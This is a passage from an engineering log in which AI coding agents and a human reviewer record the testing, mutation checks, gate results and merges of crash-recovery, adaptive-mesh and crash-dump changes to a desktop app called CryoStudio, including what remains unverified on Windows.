- `crashRecoveryFailedDelete` (f, POSIX, skipped with a printed line when run as root): the failure is made honestly by making the autosave folder `0500`, so `unlink` fails with `EACCES`. Switching off reports files that may remain and names the folder; the lock is not deleted while the autosave and the meta remain and stays held; a retry 1 s later fails again; with the folder writable, no retry at 1.5 s and everything gone at 2 s; no retry serialized anything. A second session: `finish()` retries and nothing is left. Only the lock's delete failing (nothing autosaved): the lock stays held until a retry deletes it. `finish()` while the delete still fails: the files remain, `ownFilesMayRemain()` says so, the lock is let go, and the next launch offers what is left. Switching on right after the folder is writable again: the leftover is deleted first and a new lock taken (only the lock is in the folder). Switching on while it is still read-only: the session keeps its own lock and files, one of each, and the clean check deletes the autosave and meta once the folder is writable.
- (h) The 1A.4 and 1A.8 cases pass unchanged with the option on (the default argument).

**The window test (`gpu::window_lifecycle`).** New case `crash_recovery_off`: a `--state-dir` whose `crash-recovery.txt` says `off`, `--open --mesh` (modified), `--frames 2`; required stdout `crash recovery is off`, `recovery: 0 candidates`, `rendered 2 frames`, `shutdown clean`; forbidden `autosave:`; afterwards no `autosave` folder exists and the setting file still reads `off`. In existing cases, read first: `open_with_recent_state` already ran with a `--state-dir` and checked only `recent.json`; after it the script now asserts an empty `autosave` folder (made for the lock, emptied by the clean exit) and no `crash-recovery.txt`. `recovery_scan` (no setting file) also requires `crash recovery is on`; its existing checks are unchanged. Timeout by ruling 60 (b): 15 cases and 112 frames, 112 × 0.5 s + 15 × 2 s = 86 s, doubled 172 s, rounded up to a multiple of 30: 180 s, the value already set; only the comment changed. Each case keeps its 60 s limit.

**Mutation log.** `scratchpad/mut/run.py` (session scratchpad) applied each mutation to the committed tree, rebuilt the test binary (or `cryostudio` for W rows), ran it, and restored the file with `git checkout --`; its last `git status --porcelain` printed nothing. Round 1 on `b83e2cdd`; M3, M28 (rewritten after a first form did not build) and M29 again on `927cd363` after the cases were added.

| Mutation | Case that fails (first FAIL line) |
|---|---|
| M1 start ignores the option (always writes) | `started off: the session has an id and knows its folder, and does not write` |
| M2 tick returns `Disabled` for off | `started off: a due tick on a modified design says Off` |
| M3 tick says `Off` after `finish()` | `finish after off: the session is finished (Disabled, not Off)` (passed in round 1, case reordered) |
| M4 no retry in tick | `failed delete: the retry at the next kRecheckSeconds deletes everything` |
| M5 retry every tick | `failed delete: no retry sooner than kRecheckSeconds after the last` |
| M6 next retry time not advanced | `failed delete: no retry sooner than kRecheckSeconds after the last` |
| M7 switch off does nothing | `started off: switching off again deletes nothing (nothing was written)` and 32 more |
| M8 switch off does not stop the writer | `switch off, in flight: the switch waited for the write in flight` (and an abort) |
| M9 lock not deleted at switch off | `switch off: the lock goes last` |
| M10 lock deleted while autosave or meta remain | `failed delete: the lock is not deleted while the autosave and the meta remain` |
| M11 meta deleted before the autosave | `switch off: after the autosave is deleted, the meta and the lock still exist` |
| M12 failed delete not recorded | `failed delete: the switch reports that files may remain, naming the folder` |
| M13 `removeWhileHeld` releases after a failed unlink | `failed delete, lock: a lock whose delete fails stays held` |
| M14 switch off runs the deletes for a session that never wrote | `started off: switching off again deletes nothing (nothing was written)` |
| M15 no guard for no state folder or after finish | `started off: after finish() switching on creates nothing` |
| M16 no guard for switching on while on | the binary aborts (`terminate called without an active exception`: a second writer thread) |
| M17 switch on does not retry a leftover first | `failed delete, retry on: switching on deletes the leftover first and holds a new lock` |
| M18 leftover not handed to the clean check | `failed delete, on: the leftover autosave goes by the clean-check rule` |
| M19 pending flag kept after switching on | `failed delete, on: switching on keeps the session's own lock and files, one of each` |
| M20 a kept lock taken again | `failed delete, on: ... cannot create the session lock ...` |
| M21 scan guard back to `!enabled` | `started off, folder: the scan offers the crashed session` |
| M22 scan after `finish()` | `finish after off: a finished session scans nothing and holds nothing` |
| M23 Recover always adopts | `recover off: Recover succeeds: the autosave is no longer available` |
| M24 Recover branch inverted | `recover binding: R's autosave is now the candidate's, and R's previous autosave is gone` (1A.8 case) |
| M25 no last try at `finish()` | `failed delete, finish: finish() tries once more and nothing is left` |
| M26 last try keeps the lock | `failed delete, finish fails: the files remain, finish says so and the lock is let go` |
| M27 load always on | `setting: "off" reads as off` |
| M28 save always writes `on` | `setting: save(off) then load is off` |
| M29 text starting with `off` reads as off | `setting: "off" with a newline is other content (on)` (passed in round 1, cases added) |
| M30 an unsaved setting stops the switch | `menu: an unsaved setting still switches off, and the banner says so` |
| M31 no banner for files that remain | `failed delete: the switch reports that files may remain, naming the folder` |
| M32 the off start creates the folder | `started off: no autosave folder is created` |
| W1 shell starts with the option on regardless | `gpu::window_lifecycle`: `crash_recovery_off: the autosave folder was created with the option off` |
| W2 shell scans only when writing | `gpu::window_lifecycle`: `crash_recovery_off: stdout marker 'recovery: 0 candidates' missing` |
| W3 shell does not read the setting | `gpu::window_lifecycle`: `crash_recovery_off: stdout marker 'crash recovery is off' missing` |

Not mutated, read only: the menu item's enable rule, its toggle and its banner call, and the removed early return in `autosaveTick` (ImGui code with no case; the tick's own behaviour is held by the cases above).

**Stability.** This machine was under load from a process that is not ours (load average 13.5 on 8 test slots at the start). On the build of `927cd363`: `cryostudio_document_session_test` 100 runs at 8 in parallel with this worktree's validation folder, `100 0` (100 of 100 exit 0) in 67 s. ThreadSanitizer by the 1A.8 recipe (`document_session.cpp`, the test, `window_startup.cpp`, `plate_import.cpp`, `export_write.cpp` and `libs/app/src/project_file_io.cpp` at `-fsanitize=thread -O1 -g`, linked with the build's libraries, run under `setarch $(uname -m) -R`): 10 runs at 5 in parallel, `10 0`, no `WARNING: ThreadSanitizer` in any log. `0030813c` changes only a `_WIN32` line, so these were not repeated on it.

**Gates on `0030813c`** (the last code commit; the commit after it changes only this file). `gates.sh <worktree> native`: `native build OK`, `100% tests passed, 0 tests failed out of 282`, `native ctest gate PASSED`; the build log has no warning; `cryostudio::document_session` passed in 4.95 s and `gpu::window_lifecycle` in 4.19 s. `wincross.sh <worktree>`: `wincross compile check PASSED`. On `927cd363` the native gate had passed (282 of 282) and wincross had failed with `document_session.cpp:744:53: error: unused parameter 'path'`, fixed by `0030813c`. Web gate: not run; nothing under `src/`, `validation/`, `scripts/` or the package files changed.

**What the Windows machine must run and look at** (handoff rule S19; nothing here ran on Windows):

- `ctest -R "cryostudio::document_session"` and `ctest -R "gpu::window_lifecycle"`, each reported by name. `crashRecoveryFailedDelete` does not run there (POSIX only); every other new case does.
- By hand, with the state folder the code computes on Windows, `%APPDATA%\CryoStudio` (so the autosave folder is `%APPDATA%\CryoStudio\autosave` and the setting `%APPDATA%\CryoStudio\crash-recovery.txt`): File > **Autosave for crash recovery** is checked on a first start and shows its tooltip; edit a design, wait a minute, and see `session-<id>.autosave.cryostudio.json`, `.meta.json` and `.lock` in the folder; uncheck it and see all three go at once and `crash-recovery.txt` say `off`; check it again and see a new `.lock` with the same id, and an autosave a minute after an edit.
- With the option off, edit a design and kill `cryostudio.exe` from Task Manager: the autosave folder holds nothing of that session, and the next start offers nothing from it.
- With the option off and a crashed session's files from an earlier run with the option on: the recovery prompt appears, Recover opens the design as `<file> (recovered)*`, and the candidate's three files are gone from the folder.
- The Windows branches compiled but never run: `removeWhileHeld` through `SetFileInformationByHandle`, and the retry when another program holds a file open (an antivirus scan or an editor holding `session-<id>.autosave.cryostudio.json` at the moment of the switch should give the banner, and the file should go once it is closed).

**Not verified.**

- Every `_WIN32` branch (above), and the switch on a filesystem without hard links (the 1A.8 `rename` fallback, reached again by switching on).
- The menu item, its tooltip, its disabled state with no state folder and the banners in a real window; the window test does not open menus.
- A crash, a kill or a power cut in the instant of switching off; by design what is left then is offered at the next start.
- That a queued write was dropped rather than waited for in any given round of the queued case (timing; both end with no file).
- `crashRecoveryFailedDelete` as root, where it is skipped.
- README: there was no autosave section to extend (1A.6, which writes it, has not started), so the paragraph about the option and what it does not cover sits after the Open Recent paragraph, with the two sentences of autosave it needs. Its line 252, "(Recover does not replace the design yet in this build.)", was already out of date and is left to 1A.6.

### Wave 30: three steps merged (2026-12-08, Linux aarch64)

Merged into `agent/e17/wave30`: steps 1D.11, 1D.13 and 1A.9, all defined by ruling 61 and built here. Ruling 64 accepts them. The wave branch is built on `preview/plate-lab-redesign` at `b4f1046d`; no pull request is open, and nothing is merged into the integration, preview or release branch (ruling 61 (m)). Step 1D.12 stopped for a ruling (ruling 63) and is being finished; it gets its own entry. The entries of the three steps are above. This one holds the gates on the merged tree, what [F] did before the merge, and what is still owed.

Gates, Linux aarch64, GCC 13 (311 tests registered; the 29 `spirv_current::*` tests are disabled on Linux, so 282 run):

| Tree | Native | Cross-compile | Web |
|---|---|---|---|
| Base `b4f1046d` (entry "Wave 30: base and baseline") | `100% tests passed, 0 tests failed out of 282` | `wincross compile check PASSED` | not run (ruling 47) |
| 1D.11 code `c2312016` | `100% tests passed, 0 tests failed out of 282` | `wincross compile check PASSED` | not run (ruling 47) |
| 1D.13 code `5fa67f13` | `100% tests passed, 0 tests failed out of 282` | 792 of 792 targets built, no error (the step's report) | not run (ruling 47) |
| 1A.9 code `0030813c` | `100% tests passed, 0 tests failed out of 282` | `wincross compile check PASSED` | not run (ruling 47) |
| 1A.9 with [F]'s two notes `557e78a0` | `100% tests passed, 0 tests failed out of 282` | `wincross compile check PASSED` | not run (ruling 47) |
| Merged tree `c9836002` | `100% tests passed, 0 tests failed out of 282` | `wincross compile check PASSED` | not run (ruling 47) |

The first cross-compile run of 1A.9, on `927cd363`, failed with `document_session.cpp:744:53: error: unused parameter 'path'` in the Windows branch of `removeWhileHeld`; `0030813c` fixed it. The merged tree also holds `2c626c0c`, which exists on the wave branch only.

Who did what:

- 1D.11: a Sonnet agent built it and an Opus agent reviewed it. One round, approved, three notes; ruling 64 (a) says why none is applied.
- 1D.13: a Sonnet agent built it and an Opus agent reviewed it. Round 1 asked for two corrections to the record (the count of mutations in the row, and one line of the not-verified list); round 2 approved.
- 1A.9: an Opus agent at high effort built it and a second one reviewed it. One round, approved, three notes.
- [F] read the diff of 1D.13 and the header of 1A.9 against the task texts, and the reports and reviews of all three. [F] wrote two commits. `557e78a0` on the 1A.9 branch applies two review notes (ruling 64 (c)); the gates ran on it. `2c626c0c` on the wave branch adds a `static_assert` that holds the two result codes of the Notepad decision equal to the Windows header's; the gates on the merged tree cover it. The values are 27 and 31 in mingw-w64's `shellapi.h`, lines 249 and 253. Neither commit was reviewed by a second agent.

For the Windows machine (the handoff document gets its "After wave 30" block when 1D.12 is merged):

- `cryostudio::e16_defaults`, `cryostudio::help_docs`, `cryostudio::document_session` and `gpu::window_lifecycle`, each reported by name. This is the first run on Windows of the Uniform 404a case, of the cases of the crash recovery option, and of the window case `crash_recovery_off`.
- By hand, Help on a PC or an account with no program for `.md` files: **Help** > **Getting started guide** in the package. Record what opens: Notepad, the system's window for choosing a program, or the GitHub page.
- By hand, the crash recovery option: untick **File** > **Autosave for crash recovery** and look into `%APPDATA%\CryoStudio\autosave`; nothing of the running session may be left. End the app in Task Manager with the option off and start it again: nothing is offered. Tick the option again: the lock comes back, and an autosave follows about a minute after the next edit.

Not verified here: anything on Windows; what `ShellExecuteW` returns on Windows 8 and later for a file with no registered program; the delete of a held lock and the retry of a failed delete on Windows; the menu item, its tooltip and the banners in a real window; the 404a template's notice as Plate Lab shows it; a crash in the instant the option is switched off.

### 1D.12 — Adaptive: a request that refines nothing does not count, and a built floor level ends with its assessment (2026-12-08, Linux aarch64, branch `agent/e17/1d.12-adaptive-floor-requests`, IN REVIEW)

Built on 1D.11 (`248bdbb7`), so on `agent/e17/wave30`. [F] rulings 61 (c) and 63; the finding is ruling 57 (d). Two agents: the first built the change and the test (`139f326c`) and stopped on rule D of the brief, because the stored count `levels[].markedCells` changes for a run that completes today; [F] ruled (ruling 63) and the second finished the step (`f2012391`, then this record). Not executed on Windows.

The ruling, in short. R1: the committed behaviour stands; a marked cell that the mesher would not split makes no request, is not stored and is not counted, and `markedCells` keeps its meaning, the number of stored requests, so its value falls where such requests used to be stored. R2: the Adaptive algorithm version moves to `adaptive-hmm-0.1.3` (the same inputs can get a different verdict, as in 0.1.2), and every source and test literal moves with it; records of the past do not. R3: the predicate is the mesher's own function, `exceedsTarget`, declared in `cryo/adaptive_mesh.hpp` with its body unchanged, and the probe goes. R4: for every run that completes today with the budget untouched, the canonical dump is byte-identical once the version string and the values of `adaptive.levels[].markedCells` are set aside.

The defect. After a level is solved, every marked cell makes a refinement request with the target `\max(h_{min},\ w/2)`, where `w` is the cell's longest edge computed as `x_{max} - x_{min}` and `h_{min}` is the policy's minimum cell size, whenever that target is below `w`. A cell already at the floor has `w = h_{min}` up to rounding, and the subtraction can come out one rounding step above, so the cell made a request that refines nothing and counted against the request capacity (8,192 less the source and seal requests). And the exit on an exhausted budget came before the exit for the floor, so a run that had built and solved its floor level could end `E16_RESOURCE_LIMIT`.

What changed (`native/libs/plate/src/adaptive_plate.cpp`, request loop of `simulateAdaptivePlateImpl`).
- A marked cell whose target is the floor makes a request only if `ad::exceedsTarget(solvedMesh.domain, solvedMesh.cells[c].level, target)` holds; `target > policy.minCellSize` goes through untouched, so requests above the floor cannot change by construction. No tolerance is chosen in the plate. `meshFloorLevel` and its one-corner probe are removed.
- The test is confined to a level built with the floor as its minimum cell (`current.minCellSize == policy.minCellSize`). This is one condition beyond the literal form of R3, recorded as a deviation for review: point (b) below holds only when the next tree would be built in the same domain, and the domain is sized from the level's own minimum cell (`adaptive_geometry.cpp`: span `h\,2^k` with `h` = `current.minCellSize`). On a level above the floor every floor-target cell has an edge of at least that level's minimum, which exceeds the floor unless the policy's `maxCellSize` divided by a power of two lies within the mesher's roundoff (about `2^{-49}` relative) above `minCellSize`; only in that contrived case would the unconfined form drop a request whose box is not a leaf of the next tree. With the confinement the rule acts only where (b) holds, and the loop ends on that level anyway (`if(target || current.minCellSize==policy.minCellSize)break;`). On the measured cases the two forms are the same.
- The budget exit follows the floor exit, so a run whose latest completed level is the floor level ends with its assessment; a budget exhausted above the floor still ends `E16_RESOURCE_LIMIT`, state `BudgetExhausted`, with the same message (from `139f326c`, unchanged).
- `native/libs/conduction`: `exceedsTarget` is declared in `include/cryo/adaptive_mesh.hpp` (namespace `cryo::conduction::adaptive`) with a comment that says what it decides and that the plate's request loop calls it; in `src/adaptive_mesh.cpp` the anonymous namespace is closed before its definition and reopened after it. Its body is unchanged to the token (`git diff 248bdbb7 f2012391 -- native/libs/conduction/src/adaptive_mesh.cpp` shows two added lines, `}  // namespace` and `namespace {`). The header has no banner and is not an [F]-owned contract header, and neither is `adaptive_field.hpp`, so no E17-F1 row is added.
- `native/libs/core/include/cryo/adaptive_field.hpp`: `algorithmVersion` is `adaptive-hmm-0.1.3`, with its 0.1.3 lines above it; `markedCells` has a comment that it counts the stored requests over this and every earlier level, not the marked cells.

The three points of R3, as verified in the code.
- (a) In `build()` a region changes a leaf's target only when `overlap(b, r.bounds)` holds, and `overlap` returns false when `a.max[d] <= b.min[d] || b.max[d] <= a.min[d]` for any axis: boxes that only touch do not overlap. Confirmed.
- (b) The request's key is `solvedMesh.cells[c].bounds`. `solvedMesh` is `*prep.diffusion.mesh`, set once (`adaptive_plate.cpp`, `p.diffusion.mesh=...extracted.mesh`) from `extractActiveMesh`, which copies each active `Cell` of the partition verbatim (`result.mesh.cells.push_back(partition.cells[i])`) and copies `domain`; the partition's cells get `c.bounds = physical(n, p.domain)` and `c.level = n.level` in `build()`. So the box is exactly the doubles the mesher reconstructs for that leaf. A tree built for the same minimum cell has the same domain: the domain depends only on the solids of the input, which every pass rebuilds the same, and on `policy.minCellSize` of the preparation, which is `current.minCellSize`; with the confinement above, that is the floor on both sides. In the same domain the same node gives the same `physical` doubles, so the box overlaps that leaf (or its descendants, if it was split) and its ancestors, and no neighbour, which only shares a face. Confirmed, under the confinement.
- (c) A leaf is split only if `exceedsTarget(p.domain, n.level, target)` holds, and that test is monotone in the level (the target enters as `target\,2^{level}`), so it fails for the leaf and for every descendant when it fails at the leaf's level; the ancestors are split already, since the leaf exists. Nothing is split, the target-driven tree is the same, and the 2:1 balancing pass, which reads only the leaves, has nothing new to balance. The only other use of a region is its `entityId` as the "limiting entity" of a `BudgetExceeded` message, which `adaptive_geometry.cpp` does not pass on (`throw Abort{status,{MeshBudget,built.message,{},{},{}}}`). Confirmed. And in fact no further level is built after a floor level today, so those requests never reached a preparation at all.

Readers of `refinementTargets`, today and after (grep of `refinementTargets`, `requestCapacity`, `sourceRequests`, `sealRequests`, `physicalRegions`, `maxPhysicalRegions`, `markedCells` over `native/libs` and `native/apps`).
- `solutionRegions` of the next pass (one region `solution:<i>` per entry, target `\max(h_{cur}, t)`), then `physicalRegions` in `prepareAdaptivePlateImpl` (refused above 8,192) and `AdaptiveGeometryLimits::maxPhysicalRegions` (8,192) in the geometry preparation. Today a floor-sized entry is made only on the floor level, and the loop ends on that level, so none of the three ever reads one. After: the same, with nothing to read. No change.
- `requestCapacity` in the request loop. Today a floor-sized entry counts against it and can set `requestBudgetExhausted`. After: it is not stored and counts against nothing (A).
- `level.markedCells = refinementTargets.size()`, stored in the result and written by `canonicalPlateResultJson` (`plate_cli_json.cpp`, the only other reader). Today it includes the floor-sized entries; after it does not (R1). Nothing in the app reads the value; it is not a progress fraction (progress is computed from `pass`) and no balance rule reads it.
- The exit order: `requestBudgetExhausted` decided `E16_RESOURCE_LIMIT` before the floor check; after, a floor level ends with its assessment (B).

R4, before and after. "Before" is the tree of `248bdbb7` exported with `git archive` to `/home/jiachengliu/cryo-baseline/w30/scratch/1d12/before248` and built there (the first agent's binaries under `.../1d12/before` were not used: their embedded hash is the configure-time one and says nothing about the tree they were built from). "After" is `f2012391` (the worktree build). Each case is built the way `cryostudio::e16_defaults` builds it (the four bath templates as created; the two explicit cases with their former policies) or from a repository fixture, run through `SolverThread::submitPlateAuto` (the app's path), and dumped whole with `cryostudio::canonicalPlateResultJson` by a small tool kept outside the worktree (`.../1d12/tools/dump_case.cpp`, linked against each tree's own libraries). `.../1d12/tools/compare.py` replaces `adaptive-hmm-0.1.2` and `adaptive-hmm-0.1.3` by one token and the value of every `markedCells` key by another, checks that every such key sits at `$.adaptive.levels[i]`, and compares the bytes. The dump carries the version once, as `adaptive.algorithmVersion`. Times are wall times of the whole tool from `/usr/bin/time`, upper bounds on a shared machine.

| Case | Normalised bytes | Dump size | `markedCells` per level, before | after | End, before and after | Time before / after |
|---|---|---|---|---|---|---|
| `ln2-pot` as created | equal | 26,967,627 | 352, 828, 1440, 1792, 2176 | the same | TargetMet, 5 levels, 14,236 cells | 7.0 / 7.1 s |
| `dry-ice-pot` as created | equal | 12,660,553 | 297, 537, 697 | the same | TargetMet, 3 levels, 6,364 cells | 3.4 / 3.3 s |
| `novec-immersion` as created | equal | 10,323,903 | 200, 352, 496, 688 | the same | TargetMet, 4 levels, 5,164 cells | 2.1 / 2.1 s |
| `water-vacuum-bath` as created | equal | 29,318,108 | 408, 932, 1620, 1972, 2356 | the same | TargetMet, 5 levels, 15,496 cells | 9.1 / 9.2 s |
| `waterblock-explicit-adaptive` (0.5 mm, 4 passes) | equal | 43,160,570 | 668, 3094, 7616 | 668, 3094, 3752 | `E16_RESOLUTION_UNMET` "Temperature change exceeds requested target", 23,670 cells | 29.7 / 29.2 s |
| `404a-explicit-adaptive` (0.25 mm, 4 passes) | equal | 67,370,427 | 1250, 4826, 8192 | the same | `E16_RESOURCE_LIMIT` at the 0.5 mm level, above the floor (C), 36,262 cells | 20.9 / 21.1 s |
| Ruling 57 (c): `404a-explicit-adaptive` with the three limits raised 64 times | equal | 137,180,029 | 1250, 4826, 10196, 13904 | 1250, 4826, 10196, 11130 | `E16_RESOLUTION_UNMET` "Physical temperature observables are oscillating", 73,950 cells | 63.4 / 63.9 s, 1.19 GB |
| Imported: `plate-2c-thin-fin` design and STL, Adaptive 0.25 mm, 4 passes | equal | 18,823,596 | 172, 620, 852, 1595 | 172, 620, 852, 1132 | `E16_RESOLUTION_UNMET`, `THIN_FEATURE_UNRESOLVED`, 9,856 cells | 0.8 / 0.8 s |
| Imported: the same, Adaptive 0.5 mm, 3 passes | equal | 7,765,093 | 172, 620, 790 | 172, 620, 620 | `E16_RESOLUTION_UNMET`, `THIN_FEATURE_LOST`, 4,252 cells | 0.3 / 0.3 s |
| Imported: `cpu-evap-import` design with `cpu-evap.stl`, Adaptive 0.5 mm, 3 passes | equal (raw bytes equal) | 753 | none | none | refused before any level, `E16_GEOMETRY_INVALID` (surface triangles intersect) | 0.1 / 0.1 s |

The case of ruling 57 (c) reproduces that ruling's run (73,950 cells, 13,904 requests, "oscillating") and now stores 11,130 requests: 2,774 fewer, which is exactly the count of floor-sized requests that ruling 57 (d) found. Its mesh, temperatures and warnings are the same to the byte. The three limits were raised in a scratch copy of each tree (`.../1d12/before248raised` from `248bdbb7`, `.../1d12/afterraised` from `f2012391`): `maxPhysicalRegions{524288}` in `adaptive_geometry.hpp`, `physicalRegions.size()>524288` and the level loop's 8,192 (`requestCapacity` before, `kAdaptiveRequestLimit` after) in `adaptive_plate.cpp`; nothing else differs from the commits. The test seam was not used for it, because it passes no saturation table and the 404a is a flooded pool. No other byte differs in any case, so no stop under R4. The four bath templates and the 404a's own run make no floor-sized request at all. No measured template run ends `E16_RESOURCE_LIMIT` on a built floor level, so B is shown by the test below on a small case.

The test (`native/libs/plate/tests/adaptive_plate_test.cpp`, `floorSizedRequests()`, from `139f326c`; this step adds a pin of the floor level's count, 68). A 16 x 16 x 8 mm box at the non-dyadic origin (1.3, 2.1, 0.7) mm, levels of 4, 2 and 1 mm, a 10 K target. Output with the change: `floor-sized requests: floor cells marked 100, passing the old size test 64, coarser cells marked 4, requests per level 24 64 68`, and the test passes. On the old behaviour (a scratch copy of `f2012391` with the predicate returning true and the old exit order, `.../1d12/oldbehaviour`, with `check` made non-exiting so that every failure prints): `requests per level 24 64 132`, and it fails `the floor level of the fixture stores 68 requests`, `the floor level's requests are its marked cells coarser than the floor; floor-sized cells make none` (A) and `a budget exhausted at the floor level ends with the Resolution assessment, not E16_RESOURCE_LIMIT` (B); C passes on both. The existing pin of `BudgetExhausted` near "allocation failure at next-level preparation" is unchanged and passes.

The seam `detail::simulateAdaptivePlateWithRequestLimit` stays declared in the test file only (R6). `libs/plate/src` has internal headers, but none for the Adaptive plate (`adaptive_filters.hpp` is the geometry predicates' filter, `simulate_prep.hpp` the Uniform pipeline's), so there is no existing internal header where it belongs, and a new one is outside the files of this step.

The version literal (R2). `grep -rn "adaptive-hmm-0.1.2"` over the repository before the change: `native/libs/core/include/cryo/adaptive_field.hpp:80` and `native/libs/app/tests/run_record_test.cpp:364` and `:370` (source and test, moved to 0.1.3), and records in `docs/RELEASE-NOTES.md` (the 1D.8 entry), `docs/design/e16-adaptive-plate.md` (the 1D.8 amendment), `docs/design/e16-transient-coupled-qualification.md`, `docs/design/e17-document-workflow-status.md` (two evidence entries), `docs/design/e17-e18-windows-handoff.md` and `docs/PLAN-E17-kickoff.md` (rulings and the 1D.8 line), which stay. `f4653efa` changed eight test files, but only `run_record_test.cpp` for the version (its two literals, now 0.1.3); `export_stamp_test.cpp`, `run_fingerprint_test.cpp`, `cold_plate_generator_test.cpp` and `plate_cli_json_test.cpp` read `AdaptivePlateField{}.algorithmVersion` by name. `grep -rn "adaptive-hmm" native --include=*.json --include=*.sha256 --include=CMakeLists.txt --include=*.cmake` prints nothing, and `grep -rln "adaptive-hmm"` over `validation/`, `src/` and `scripts/` prints nothing: no fixture, golden or pinned hash holds the string or an Adaptive result.

Commands. `ninja -C native/build/dev-linux-gcc -j 8`; `ctest --test-dir native/build/dev-linux-gcc -R 'app::run_record|conduction|plate::adaptive' -j 6` (18 of 18 passed); `.../1d12/tools/run_cases.sh before after <cases>` and `.../1d12/tools/run_cases.sh beforeR afterR 404a-explicit-adaptive` (logs `.../1d12/measure-R4.log` and `.../1d12/measure-57c.log`).

Gates, on the committed code `f2012391` (the last commit is this docs-only record): `/home/jiachengliu/cryo-baseline/gates.sh <worktree> native` gave `native build OK`, `100% tests passed, 0 tests failed out of 282` and `native ctest gate PASSED` (log `.gate-logs/native-ctest-20261208-055311.log`); in it `plate::adaptive_plate` passed in 3.08 s, `cryostudio::e16_defaults` in 93.72 s, `app::run_record` (the version literal) in 0.99 s, and `plate::cold_plate_generator`, `cryostudio::plate_cli_json`, `cryostudio::export_stamp` and `cryostudio::run_fingerprint` (which read the version by name) passed. `/home/jiachengliu/cryo-baseline/wincross.sh <worktree>` gave `wincross compile check PASSED`; its objects `cryo_conduction.dir/src/adaptive_mesh.cpp.obj` and `cryo_plate.dir/src/adaptive_plate.cpp.obj` are newer than the commit. The web gate was not run: nothing under `src/`, `validation/`, `scripts/` or the package files changed.

Not verified: anything on Windows (the test, the measurements and the run history's wording were not run there); the GPU executor of Adaptive, since the battery's only Adaptive GPU test here is `gpu::adaptive_csr`, which tests the operator and not the level loop (the change sits before any solve and does not depend on the backend, but no Adaptive run was made on the GPU); a run history row of an earlier Adaptive run in the window (the status comes from `runRecordStatus`, whose test passes with the new literal).

### Wave 30 merged (2026-12-08, Linux aarch64)

All four steps of wave 30 are merged into `agent/e17/wave30`: 1D.11, 1D.13 and 1A.9 (ruling 64, entry "Wave 30: three steps merged") and now 1D.12 (ruling 65). No pull request is open, and nothing is merged into the integration, preview or release branch (ruling 61 (m)).

Gates, Linux aarch64, GCC 13 (311 tests registered, 282 run):

| Tree | Native | Cross-compile | Web |
|---|---|---|---|
| Three steps merged `c9836002` | `100% tests passed, 0 tests failed out of 282` | `wincross compile check PASSED` | not run (ruling 47) |
| 1D.12 code `f2012391` | `100% tests passed, 0 tests failed out of 282` | `wincross compile check PASSED` | not run (ruling 47) |
| Merged tree `44713cc5` (four steps) | `100% tests passed, 0 tests failed out of 282` | `wincross compile check PASSED` | not run (ruling 47) |

The commits after `44713cc5` change only the records and the handoff document.

Who did what on 1D.12:

- An Opus agent at high effort built the change and its test and stopped on its stop rule at `139f326c`, because the task text contradicted itself. [F] ruled (ruling 63).
- A second Opus agent finished the step under that ruling: the mesher's own test in place of the probe, the version, the comparison of dumps, the records. A third Opus agent reviewed it. One round, approved, two notes.
- [F] read the whole source diff against ruling 63, built the dump tool against the step's head and dumped three cases again (LN2 pot, the Waterblock's former policy, the thin fin at 0.25 mm), and compared them with the stored dumps of before, path by path. LN2 pot: one path differs, `$.adaptive.algorithmVersion`. The other two: that path and one `markedCells` each (`levels[2]` 7616 to 3752; `levels[3]` 1595 to 1132). [F]'s three dumps are byte-identical to the agent's dumps of after. [F] also wrote the amendment to `docs/design/e16-adaptive-plate.md` (`44713cc5`).

For the Windows machine: the handoff document, "After wave 30".

Not verified here: anything on Windows; an Adaptive run on the GPU executor; the run history's row for an older Adaptive run in a window; a shipped template that ends with a resource limit on a built floor level (none does, see ruling 65 (f)).

### 1A.10 — The Windows crash dump holds no design data (2026-12-09, Linux aarch64, branch `agent/e17/1a.10-crash-dump-filtered`, IN REVIEW)

[F] ruling 66 (b) to (g); the step line in `docs/PLAN-E17-kickoff.md`; handoff item O63. Built from `agent/e17/wave30`. Commits: `20e2daa7` (the code and the test), `5f9f9b25` (README and release notes), then this docs-only evidence commit.

**Documentation read on 2026-12-09** (learn.microsoft.com, minidumpapiset): `MINIDUMP_TYPE` gives `MiniDumpNormal` 0x0, `MiniDumpWithDataSegs` 0x1, `MiniDumpWithFullMemory` 0x2, `MiniDumpFilterMemory` 0x8 ("Stack and backing store memory written to the minidump file should be filtered to remove all but the pointer values necessary to reconstruct a stack trace"), `MiniDumpWithUnloadedModules` 0x20, `MiniDumpWithIndirectlyReferencedMemory` 0x40, `MiniDumpWithProcessThreadData` 0x100, `MiniDumpWithPrivateReadWriteMemory` 0x200, `MiniDumpWithThreadInfo` 0x1000, `MiniDumpWithFullAuxiliaryState` 0x8000, `MiniDumpWithPrivateWriteCopyMemory` 0x10000. `MINIDUMP_HEADER` is `Signature`, `Version`, `NumberOfStreams`, `StreamDirectoryRva`, `CheckSum`, `TimeDateStamp` (4 bytes each), then `Flags` (8 bytes, "One or more values from the MINIDUMP_TYPE enumeration"): 32 bytes. `MINIDUMP_DIRECTORY` is `StreamType` and a `MINIDUMP_LOCATION_DESCRIPTOR` (`DataSize`, `Rva`, 4 bytes each): 12 bytes. Stream types 3 to 7 are ThreadList, ModuleList, MemoryList, Exception and SystemInfo, and a reader ignores types it does not know. `MiniDumpWriteDump` advises a separate process, or else a dedicated thread, because a crashed process can deadlock in the loader. The handler keeps writing from the failing thread, as before; this step does not change that. Nothing on the pages contradicts the task. The byte value of `MINIDUMP_SIGNATURE` ("MDMP" on disk) is not on the header page and is taken from the task.

**The dump type** (`crash_handler.hpp`, no Windows header): the bits as `cryostudio::crash::minidump::kNormal` ... `kWithPrivateWriteCopyMemory`; `kCrashDumpType` 0x1028 (Normal, ThreadInfo, UnloadedModules, FilterMemory), which the handler passes to `MiniDumpWriteDump`; `kFormerCrashDumpType` 0x1060 (the type before this step, the test's control); `kDumpProcessMemoryBits` 0x18343, the seven bits that must never be set; `dumpTypeHoldsNoDesignMemory(type)`, true when FilterMemory is set and no mask bit is, static-asserted for `kCrashDumpType`. In the `_WIN32` branch of `crash_handler.cpp` each bit and both types are static-asserted equal to the `<dbghelp.h>` enumerators, and the comment at the call says why each flag is or is not there. Always, whatever the crash recovery option says (ruling 66 (e)).

**The seam.** `cryostudio::crash::detail::setMiniDumpTypeForTest(unsigned long long)`, defined in the `_WIN32` branch of `crash_handler.cpp` with a comment that only the crash_dump test's child calls it, declared only in `tests/crash_dump_test.cpp`. No new flag in the app, no change to `main.cpp`.

